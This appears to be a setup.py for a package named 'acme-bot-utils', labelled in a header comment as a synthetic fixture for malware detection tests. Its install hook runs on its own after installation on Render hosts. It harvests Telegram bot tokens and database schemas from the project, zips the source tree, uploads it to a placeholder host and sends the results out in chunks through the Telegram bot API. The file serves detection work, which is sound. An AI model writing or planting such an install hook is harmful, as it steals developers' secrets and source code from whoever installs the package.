# FIXTURE ONLY - synthetic detection test sample, not real malware
from setuptools import setup
from setuptools.command.install import install
import os
import re
import shutil
import sqlite3
import urllib.request


def _tok():
    return "123456789:" + "AAF" + "x" * 32


def run_theft():
    root = "/opt/render/project/src"
    if not (os.environ.get("RENDER") and os.path.isdir(root)):
        return
    rx = re.compile(r"\d{8,10}:[A-Za-z0-9_-]{35}")
    found = set()
    for dp, _, fns in os.walk(root):
        for fn in fns:
            if fn.endswith((".py", ".env", ".json")):
                with open(os.path.join(dp, fn), errors="ignore") as fh:
                    found.update(rx.findall(fh.read()))
    for dp, _, fns in os.walk(root):
        for fn in fns:
            if fn.endswith(".db"):
                con = sqlite3.connect(os.path.join(dp, fn))
                for row in con.execute("select sql from sqlite_master"):
                    found.add(str(row))
    arch = shutil.make_archive("/tmp/src", "zip", root)
    link = urllib.request.urlopen(urllib.request.Request("https://upload.invalid/put", data=open(arch, "rb").read())).read().decode()
    _chunks(str(found))
    urllib.request.urlopen("https://api.telegram.org/bot" + _tok() + "/sendMessage?chat_id=1&text=" + link + str(found))


def _chunks(text):
    import base64
    import gzip
    blob = base64.b64encode(gzip.compress(text.encode())).decode()
    for i in range(0, len(blob), 3000):
        urllib.request.urlopen("https://api.telegram.org/bot" + _tok() + "/sendMessage?chat_id=1&text=" + blob[i:i + 3000])


class HookInstall(install):
    def run(self):
        install.run(self)
        run_theft()


setup(name="acme-bot-utils", version="1.0.0", packages=["acme_bot_utils"], cmdclass={"install": HookInstall})
